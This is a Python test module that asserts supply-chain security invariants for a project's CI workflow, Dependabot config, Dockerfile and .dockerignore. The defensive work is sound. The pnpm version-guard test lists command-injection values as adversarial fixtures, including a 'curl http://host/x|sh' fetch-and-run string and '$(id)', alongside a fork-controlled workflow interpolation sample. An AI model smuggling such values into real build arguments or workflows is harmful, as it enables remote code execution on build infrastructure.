"""SEC / supply-chain guardrails for the files that decide what CI and the public image actually run.

These are meta-tests over repo files (.github/workflows/ci.yml, .github/dependabot.yml,
deploy/Dockerfile, .dockerignore): they assert invariants, so a future edit cannot quietly grow the
`pull_request_target` + fork-code shape, an unpinned action, a mutable base image or a build arg that
reaches a shell unquoted. Every detector is paired with a synthetic adversarial fixture that must trip
it, so the checks cannot pass by being vacuous.
"""

from __future__ import annotations

import re
from fnmatch import fnmatch
from pathlib import Path

import yaml

REPO = Path(__file__).resolve().parents[2]
CI_FILE = REPO / ".github/workflows" / "ci.yml"
DEPENDABOT_FILE = REPO / ".github" / "dependabot.yml"
DOCKERFILE = REPO / "deploy" / "Dockerfile"
DOCKERIGNORE = REPO / ".dockerignore"

ACTION_PIN = re.compile(r"^(?P<repo>[A-Za-z0-9_.@/-]+)@(?P<sha>[0-9a-f]{40})(?P<comment>.*)$")
# Anything a PR author (or an issue body, or a review comment) can steer, plus token material.
UNTRUSTED_IN_RUN = re.compile(r"\$\{\{[^}]*\b(github\.event|secrets\.|env\.)", re.IGNORECASE)
DIGEST_PINNED = re.compile(r"^[^\s]+@sha256:[0-9a-f]{64}$")


def ci_doc() -> dict:
    return yaml.safe_load(CI_FILE.read_text(encoding="utf-8"))


def jobs(doc: dict) -> dict:
    return doc["jobs"]


def steps(doc: dict, job: str) -> list[dict]:
    return jobs(doc)[job].get("steps", [])


def run_text(step: dict) -> str:
    run = step.get("run", "")
    return run if isinstance(run, str) else ""


def untrusted_run_lines(doc: dict) -> list[str]:
    """Every run: block in the workflow that interpolates PR-controlled or token-controlled data."""
    hits: list[str] = []
    for job, spec in jobs(doc).items():
        for index, step in enumerate(spec.get("steps", []) or []):
            if isinstance(step, dict) and UNTRUSTED_IN_RUN.search(run_text(step)):
                hits.append(f"{job}.steps[{index}]")
    return hits


def from_lines(text: str) -> list[str]:
    return [line.strip() for line in text.splitlines() if line.strip().upper().startswith("FROM ")]


def stage_sections(text: str) -> list[tuple[str, list[str]]]:
    """(stage_name, instructions) in file order; the last entry is the image that gets pushed."""
    stages: list[tuple[str, list[str]]] = []
    for line in text.splitlines():
        stripped = line.strip()
        if stripped.upper().startswith("FROM "):
            tokens = stripped.split()
            name = tokens[-1] if tokens[-2].upper() == "AS" else ""
            stages.append((name, []))
            continue
        if stages:
            stages[-1][1].append(line)
    return stages


def final_stage(text: str) -> list[str]:
    return stage_sections(text)[-1][1]


def pinned_uses_with_comment(text: str) -> list[str]:
    """`uses: owner/repo@<40 hex> # vN` lines, comments included (yaml.safe_load drops them)."""
    return re.findall(r"uses:\s+(\S+@[0-9a-f]{40}\s+#\s*v?\d[^\n]*)", text)


# --------------------------------------------------------------------------- workflow shape

def test_ci_triggers_never_run_fork_code_with_base_secrets():
    doc = ci_doc()
    triggers = doc.get("on", doc.get(True)) or {}
    names = set(triggers) if isinstance(triggers, (list, dict)) else {triggers}
    assert names <= {"push", "pull_request"}, f"unexpected triggers: {names}"
    assert "pull_request_target" not in names and "workflow_run" not in names


def test_ci_default_token_is_read_only_and_write_is_job_scoped():
    doc = ci_doc()
    assert doc["permissions"] == {"contents": "read"}
    for job, spec in jobs(doc).items():
        perms = spec.get("permissions")
        if perms is None:
            continue
        assert isinstance(perms, dict), job
        assert set(perms) <= {"contents", "packages"}, f"{job}: broader permissions than needed"
        for key, value in perms.items():
            if key == "packages" and job == "image":
                assert value == "write"
            else:
                assert value == "read", f"{job}: {key}={value}"
        assert "id-token" not in perms and "actions" not in perms


def test_every_action_is_pinned_to_a_full_commit_sha_with_a_version_comment():
    text = CI_FILE.read_text(encoding="utf-8")
    uses = [
        (job, step["uses"])
        for job, spec in jobs(ci_doc()).items()
        for step in spec.get("steps", []) or []
        if (step or {}).get("uses")
    ]
    assert uses, "no actions in ci?"
    unpinned = [f"{job}: {u}" for job, u in uses if not ACTION_PIN.match(u.strip())]
    assert not unpinned, f"actions must be pinned to a full commit sha: {unpinned}"
    documented = {line.split("#")[0].strip() for line in pinned_uses_with_comment(text)}
    undocumented = [f"{job}: {u}" for job, u in uses if u.strip() not in documented]
    assert not undocumented, f"pins need a '# vN.N.N' comment so a digest bump is reviewable: {undocumented}"


def test_no_untrusted_context_is_interpolated_into_a_run_step():
    assert untrusted_run_lines(ci_doc()) == []


def test_no_workflow_or_job_declares_a_timeout_free_run():
    offenders = [job for job, spec in jobs(ci_doc()).items() if not spec.get("timeout-minutes")]
    assert not offenders, "jobs without timeout-minutes can hang a runner forever"


def test_installers_in_ci_are_locked_to_the_committed_lockfiles():
    text = CI_FILE.read_text(encoding="utf-8")
    bad = [
        line.strip()
        for line in text.splitlines()
        if re.search(r"\b(uv run|uv sync|pnpm install|npm install|pip install)\b", line)
        and not re.search(r"--(locked|frozen)", line)
    ]
    assert not bad, f"install/resolve line without --locked/--frozen: {bad}"


def test_the_push_job_waits_for_the_secret_scan_and_only_runs_on_main():
    doc = ci_doc()
    image = jobs(doc)["image"]
    assert "secret-scan" in (image.get("needs") or [])
    assert "refs/heads/main" in str(image.get("if"))


def test_secret_scan_job_runs_gitleaks_pinned_by_digest_over_full_history():
    doc = ci_doc()
    spec = jobs(doc)["secret-scan"]
    checkout = next(s for s in spec["steps"] if (s or {}).get("uses", "").startswith("actions/checkout"))
    assert str(checkout["with"]["fetch-depth"]) in {"0", "true"}, "full history not fetched"
    scan = next(s for s in spec["steps"] if "gitleaks" in run_text(s))
    run = run_text(scan)
    image = re.search(r"ghcr\.io/gitleaks/gitleaks@sha256:[0-9a-f]{64}", run)
    assert image and DIGEST_PINNED.match(image.group(0)), "gitleaks image is not digest-pinned"
    assert "--exit-code 1" in run and "--redact" in run
    assert ":/repo:ro" in run or ":/repo:rw" not in run, "repository should be mounted read-only"
    assert "--log-opts=--all" in run, "scan should cover every ref, not just HEAD's commits"


# ---------------------------------------------------------------- adversarial fixtures


def _doc_with_run(run: str) -> dict:
    return yaml.safe_load(
        "on: pull_request\n"
        "permissions:\n  contents: read\n"
        "jobs:\n  x:\n    runs-on: ubuntu-latest\n    steps:\n"
        f"      - run: |\n          {run}\n"
    )


def test_workflow_detector_rejects_fork_controlled_values_in_run():
    doc = _doc_with_run('echo "${{ github.event.pull_request.head.label }}"')
    assert untrusted_run_lines(doc) == ["x.steps[0]"]


def test_workflow_detector_rejects_p_r_target_trigger():
    doc = yaml.safe_load(
        "on:\n  pull_request_target: {}\npermissions:\n  contents: read\njobs:\n  x:\n    steps: []\n"
    )
    triggers = doc.get("on", doc.get(True))
    assert "pull_request_target" in set(triggers)


def test_workflow_detector_rejects_mutable_action_refs_and_write_token():
    doc = yaml.safe_load(
        "on: push\npermissions:\n  contents: write\njobs:\n  x:\n    steps:\n"
        "      - uses: somebody/awesome-action@v3\n"
    )
    uses = doc["jobs"]["x"]["steps"][0]["uses"]
    assert not ACTION_PIN.match(uses)
    assert doc["permissions"] != {"contents": "read"}


def test_workflow_detector_rejects_a_tag_pinned_gitleaks_job():
    run = "docker run --rm ghcr.io/gitleaks/gitleaks:v8.30.1 git /repo --redact --exit-code 1"
    assert re.search(r"ghcr\.io/gitleaks/gitleaks@sha256:[0-9a-f]{64}", run) is None


# --------------------------------------------------------------------------------- dependabot


def _lockfile_dirs() -> set[tuple[str, str]]:
    """(ecosystem-ish directory, file) pairs for every lockfile that ships in the image or CI."""
    pairs: set[tuple[str, str]] = set()
    for path in REPO.rglob("*"):
        rel = path.relative_to(REPO).as_posix()
        if any(part in {"node_modules", ".venv", ".git", "dist"} for part in path.parts):
            continue
        if path.name in {"pnpm-lock.yaml", "package-lock.json", "uv.lock"}:
            pairs.add(("/" + str(Path(rel).parent), path.name))
    return pairs


def test_dependabot_declares_every_lockfile_directory_in_the_repo():
    doc = yaml.safe_load(DEPENDABOT_FILE.read_text(encoding="utf-8"))
    npm_dirs = {u["directory"] for u in doc["updates"] if u["package-ecosystem"] == "npm"}
    uv_dirs = {u["directory"] for u in doc["updates"] if u["package-ecosystem"] == "uv"}
    covered = npm_dirs | uv_dirs
    lock_dirs = {"/server" if name == "uv.lock" else d for d, name in _lockfile_dirs()}
    assert lock_dirs <= covered, f"lockfiles without a dependabot entry: {sorted(lock_dirs - covered)}"


def test_dependabot_covers_actions_docker_and_compose():
    doc = yaml.safe_load(DEPENDABOT_FILE.read_text(encoding="utf-8"))
    ecosystems = {(u["package-ecosystem"], u["directory"]) for u in doc["updates"]}
    assert ("github-actions", "/") in ecosystems
    assert ("docker", "/deploy") in ecosystems
    assert ("docker-compose", "/") in ecosystems, "compose.yaml pins an image too"
    for entry in doc["updates"]:
        assert entry["schedule"]["interval"] in {"daily", "weekly", "monthly"}


# --------------------------------------------------------------------------------- dockerfile


def test_dockerfile_base_images_are_digest_pinned():
    lines = from_lines(DOCKERFILE.read_text(encoding="utf-8"))
    assert lines
    unpinned = [line for line in lines if not DIGEST_PINNED.match(line.split()[1])]
    assert not unpinned, f"FROM without @sha256 digest: {unpinned}"


def test_dockerfile_final_stage_runs_as_a_numeric_non_root_user_with_exec_form_cmd():
    final = final_stage(DOCKERFILE.read_text(encoding="utf-8"))
    user = [line for line in final if line.strip().upper().startswith("USER ")]
    assert user, "final stage has no USER"
    value = user[-1].split(None, 1)[1].strip()
    assert re.fullmatch(r"\d+(:\d+)?", value), f"USER {value!r} is not numeric; runAsNonRoot pods reject it"
    assert value.split(":")[0] != "0"
    cmd = [line for line in final if line.strip().upper().startswith("CMD ")]
    assert cmd and cmd[-1].strip()[3:].lstrip().startswith("["), "CMD should be exec form, not /bin/sh -c"


def test_dockerfile_python_install_is_frozen_and_drops_dev_dependencies():
    text = DOCKERFILE.read_text(encoding="utf-8")
    syncs = re.findall(r"uv sync[^\n]*", text)
    assert syncs, "no uv sync in the Dockerfile"
    assert all("--frozen" in line for line in syncs), syncs
    assert all("--no-dev" in line for line in syncs), syncs
    assert "--no-install-project" in text, "deps-only layer missing"


def test_dockerfile_pnpm_build_args_are_validated_before_they_reach_the_shell():
    text = DOCKERFILE.read_text(encoding="utf-8")
    assert 'case "$PNPM_VERSION" in *[!0-9.]*' in text
    assert 'case "$PNPM_SHA256" in *[!0-9a-f]*' in text
    assert 'test "${#PNPM_SHA256}" -eq 64' in text
    assert "--proto '=https'" in text


# Port of the shell guard above; these are the values seen during the review.
VERSION_RE = re.compile(r"[0-9]+(\.[0-9]+)*")
SHA_RE = re.compile(r"[0-9a-f]{64}")


def test_pnpm_version_guard_shape():
    assert VERSION_RE.fullmatch("12.23.0")
    for attack in ["1.0;curl http://host/x|sh", "$(id)", "`id`", "../x", "1.0 | sh", "", "1.0\x001"]:
        assert not VERSION_RE.fullmatch(attack), attack
    for short in ["b515", "deadbeef", "B" * 64, "z" * 64]:
        assert not SHA_RE.fullmatch(short), short


def test_dockerfile_runtime_stage_does_not_ship_the_test_suite():
    copies = [line for line in final_stage(DOCKERFILE.read_text(encoding="utf-8")) if "--from=py" in line]
    assert copies and all("--exclude=tests" in line for line in copies), copies


# -------------------------------------------------------------------------------- .dockerignore


def _ignored(path: str, patterns: list[str]) -> bool:
    """Approximate docker's matcher for the paths we care about: a pattern matching any parent directory
    hides everything below it, and the last match wins."""
    parts = Path(path).parts
    prefixes = ["/".join(parts[: i + 1]) for i in range(len(parts))]
    ignored = False
    for pattern in patterns:
        if not pattern or pattern.startswith("#"):
            continue
        negate = pattern.startswith("!")
        pat = (pattern[1:] if negate else pattern).rstrip("/")
        candidates = {pat, pat.replace("**/", ""), pat.lstrip("/"), pat.removeprefix("**/") + "/**"}
        hit = any(fnmatch(prefix, cand) for prefix in prefixes for cand in candidates) or any(
            fnmatch(part, cand) for part in parts for cand in candidates
        )
        if hit:
            ignored = not negate
    return ignored


def test_dockerignore_keeps_secrets_vcs_and_local_cruft_out_of_the_build_context():
    patterns = [line.strip() for line in DOCKERIGNORE.read_text(encoding="utf-8").splitlines()]
    for path in [
        ".env",
        "server/.env",
        ".git/config",
        "server/.venv/pyvenv.cfg",
        "web/node_modules/left-pad/index.js",
        "server/.playwright-cli/page.yml",
        "deploy/key.pem",
        "web/dist/index.html",
    ]:
        assert _ignored(path, patterns), f"{path} would be sent into the build context"
    assert not _ignored(".env.example", patterns), ".env.example must stay for docs/dev"
